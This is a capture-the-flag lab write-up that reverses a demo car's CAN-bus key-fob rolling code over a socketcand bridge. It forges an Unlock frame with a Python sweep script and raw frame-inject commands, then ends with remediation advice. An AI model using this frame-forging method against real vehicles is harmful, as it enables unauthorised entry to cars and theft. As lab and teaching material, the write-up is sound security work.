---
difficulty: Hard
date: 2026-12-12
summary: Reverse a car's CAN-bus key-fob "rolling code" over a socketcand bridge, work out the frame formula, and forge an Unlock command the fob has no button for.
tags: [car-hacking, can-bus, socketcand, rolling-code, reversing]
---

# Phantom Fob

A different flavour of room — no shell, no privesc, no `root.txt`. You're plugged into the **CAN bus** of a demo vehicle. Modern cars gossip over this shared two-wire bus: doors, dashboard, engine and more all broadcast little messages that every other module can hear. You're handed a key fob that can **Lock** the car and sound the **Horn**, but it has **no Unlock button**. The manufacturer claims the unlock command "can't be copied." The brief is blunt about the trick: *codes change every second — forge the signal, don't replay it.* Watch the traffic, work out how the door commands are built, and craft the Unlock message yourself.

CAN has no built-in authentication or encryption — any node on the bus is trusted by every other node — so the whole game here is reverse-engineering the message format, not breaking into anything.

> **A note on values.** Everything concrete below (the CAN ID, the action-byte codes, the unlock code) is **regenerated every time the machine redeploys**, and the target IP recycles too. So treat the specific hex as a worked example — the *method* is what transfers. Re-baseline after any redeploy.

## Recon

A full port scan of the target gives three services:

| Port  | Service    | Notes |
|-------|------------|-------|
| 22    | ssh        | OpenSSH — no creds, not the way in |
| 8080  | http       | "Instrument Cluster" live dashboard |
| 29536 | unknown    | **socketcand** — this is the interesting one |

Port **29536** is the default listen port for **socketcand**, a daemon that bridges a CAN interface over TCP. That's how you reach the car's bus without any hardware adapter. A quick `nc` confirms it:

```
$ nc 10.113.130.91 29536
< hi >
```

That `< hi >` is the socketcand handshake. The **8080** page is an "Instrument Cluster — live CAN" dashboard: a speedo, a top-down car with four door locks, status tiles (Doors, Immobiliser, Horn), and — crucially — the key fob buttons: **Lock**, **Horn**, **Immobiliser: Arm**, **Immobiliser: Disarm**. No unlock, as promised.

### How the dashboard works

The page is entirely client-side. Each fob button just does `POST /press` with `{"button":"LOCK|HORN|IMMOB_ARM|IMMOB_DISARM"}` — **the server builds the CAN frame** (rolling code and all). Live state comes back over a Server-Sent Events stream at `GET /events`:

```json
data: {"locked": true, "immob": true, "horn": false, "speed": 104.1, "fps": 190, "seen_ids": 11, "flag": null}
```

Note the `flag` field — it's `null` until the server sees the doors actually unlock on the bus, at which point it's "released on the bus" and shows up in the stream. So `/events` is both the success signal *and* where the flag lands. (There's no unlock logic in the client JS to steal — the server owns it.)

## Onto the bus

socketcand speaks a small text protocol over that same TCP socket — you can sniff and inject by typing framed commands, no kernel bridging required:

```
< hi >                 # server greets on connect
< open can0 >          # open the bus      -> < ok >
< rawmode >            # raw frame mode    -> < ok >
< frame CAN_ID SECONDS.USEC HEXDATA >     # frames stream in like this
< send CAN_ID 8 b0 b1 b2 ... b7 >         # inject a frame like this
```

Opening the bus in rawmode, the traffic is busy — a handful of IDs chatter continuously (engine/sensor noise). To find the fob's frame, press each button and diff against an idle capture. Filtering out the always-on noise IDs, exactly one ID shows up only on a press:

```
LOCK          : 3C6#05932c3cb701726a
HORN          : 3C6#050c2ddeb6017241
IMMOB_ARM     : 3C6#05f22e5be6017279
IMMOB_DISARM  : 3C6#05f92faa720172a4
```

**CAN ID `3C6`** is the fob command. Now to reverse those 8 data bytes.

## Reversing the frame

Labelling the bytes `b0 b1 b2 b3 b4 b5 b6 b7` and pressing **Horn** many times in a row (same button, so anything that stays constant is structural, anything that moves is "rolling"):

```
   b0 b1 b2 b3 b4 b5 b6 b7
   05 d4 49 f3 b6 01 72 d8
   05 b1 4a b5 b6 01 72 f2
   05 82 4b 01 b6 01 72 76
   05 1f 4c 13 b6 01 72 00
   ...
```

- `b0=05`, `b5=01`, `b6=72` — constant framing.
- `b2` steps **+1 on every frame** and never resets — a **sequence counter** (anti-replay).
- `b4` is constant for Horn (`b6`) — this is the **action byte**, and it's different per button (lock/horn/arm/disarm each have their own value).
- `b1`, `b3`, `b7` change every press — the **rolling token**.

### The rolling token is a per-second epoch

Capturing a long contiguous run and watching `b3`/`b7` reveals the structure, and the timestamps give it away — the token only changes once per **wall-clock second**:

```
b2 65..76 : b3=dc b7=e5   b1 = b2 + 0x81    (second A)
b2 77..8a : b3=9f b7=6e   b1 = b2 + 0xcd    (second B)
b2 8b..8c : b3=db b7=66   b1 = b2 + 0x01    (second C)
```

So within any one second: `b3` and `b7` are fixed, and `b1` just tracks `b2` by a constant offset `C`. That's the literal meaning of "codes change every second."

### Dead end: you can't relabel or replay

The obvious attack is to grab a valid frame and change `b4` to another action. It fails — and the failure is instructive. A forged frame identical to a real, **accepted** Horn except for `b4` gets **rejected**:

```
forged: 05 d8 f9 52 72 01 72 cd   -> REJECTED (b4 = disarm)
real  : 05 d8 f9 52 b6 01 72 cd   -> ACCEPTED (b4 = horn, same b2)
```

Byte-for-byte identical except the action byte. So **the action is authenticated** — each second's code is bound to the action, and you can't simply relabel a captured frame. Likewise you can't replay (the sequence number is spent) or bump `b2` without breaking the `b1 = b2 + C` relationship. This is exactly what "forge, don't replay" is warning about.

### The breakthrough: how the action binds in

The question becomes: are the four actions' codes within a single second *related*? Pressing all four buttons as fast as possible so they land in one epoch, and comparing:

```
        b3 b7  b4    C = b1 - b2     C - b4
LOCK    65 f1  b7       17             60
HORN    65 f1  b6       16             60
ARM     65 f1  e6       46             60
DISARM  65 f1  72       d2             60
```

Two things jump out:

1. **`b3` and `b7` are shared across all actions** that second — they're the pure per-second secret.
2. **`C − b4 = 0x60` for every action.** The action is mixed into the frame by plain modular addition.

That gives the whole recipe:

```
b1 = (b2 + b4 + K) mod 256
b3 = S3        (per-second secret)
b4 = action code
b7 = S7        (per-second secret)
```

where `S3`, `S7`, and `K` are the three per-second secrets — and you can recover all three from **any single frame** observed in the current second:

```
S3 = b3,   S7 = b7,   K = (b1 - b2 - b4) mod 256
```

Because it's reversible arithmetic over observable fields, once you've seen one frame this second you can construct a valid frame for **any** `b4` — including an action no button exists for.

## Forging the Unlock

The only remaining unknown is the **unlock action code** (a fifth `b4` value we can never observe, since there's no button). But now we can build correctly-authenticated frames for every candidate, so just sweep it:

For each candidate `b4` in `00..ff`: press Horn to grab a fresh frame → derive `S3`, `S7`, `K` and the live sequence `N = b2 + 1` → build `05 (N+b4+K) N S3 b4 01 72 S7` → inject → watch `/events` for `locked` to flip. Re-deriving the secrets each cycle makes it self-syncing across second boundaries.

The core of the sweep:

```python
def horn():                      # press Horn, return its 3C6 frame data
    drain(); press("HORN")
    # ... read the next 3C6 frame ...

press("IMMOB_DISARM")            # clear the immobiliser first
for cand in range(256):
    if cand in {0xb7, 0xb6, 0xe6, 0x72}:   # skip the known actions
        continue
    hf = horn()
    b1, b2 = int(hf[2:4],16), int(hf[4:6],16)
    b3, b7 = hf[6:8], hf[14:16]
    K  = (b1 - b2 - 0xb6) & 0xff            # 0xb6 = horn's action byte
    N  = (b2 + 1) & 0xff
    b1n = (N + cand + K) & 0xff             # b1 = (b2 + b4 + K)
    send(f"< send 3C6 8 05 {b1n:02x} {N:02x} {b3} {cand:02x} 01 72 {b7} >")
    time.sleep(0.12)
    if state["locked"] is False:
        print("unlocked with b4 =", hex(cand)); break
```

On this deploy, `b4 = 0xe2` was the unlock code — the doors dropped and the flag released onto the bus:

```
start  immob=False locked=True
*** UNLOCKED with b4=e2 ***
locked=False  FLAG=THM{redacted}
```

## The flag

Released on the bus and surfaced in the `/events` stream once the doors unlock:

```
THM{redacted}
```

**Full path:** socketcand bridge on `29536` → identify fob CAN ID `3C6` → reverse the frame into a sequence counter, a per-second secret, and an action byte → recover the formula `b1 = (b2 + b4 + K)` → sweep the unlock action code → forge the Unlock frame → flag on `/events`.

## Why it worked, and how to fix it

The "rolling code" was never cryptographic. It combined a per-second secret with a public sequence counter and the action byte using **modular addition** — a reversible operation over fields you can read straight off the bus. Worse, the same per-second secret authenticated every action, so observing a Horn handed you everything needed to mint an Unlock.

Real keyless-entry systems avoid this with a **cryptographic rolling code** — e.g. an HMAC (or KeeLoq-style cipher) over a secret, synchronised counter — so that seeing any number of past codes never lets you predict a future one or forge a code for a different command. The lessons generalise:

- **Don't build authentication out of reversible arithmetic** on observable values. Bind each command with a MAC keyed on a secret the attacker never sees.
- **Authenticate the command, not just the presence of a code** — and don't let one action's code validate another.
- On the vehicle side, **segregate and authenticate safety-critical CAN messages** (gateways, message authentication) rather than trusting any node that can put bytes on the wire.

The flag says it best: car hacking really is kind of cool.
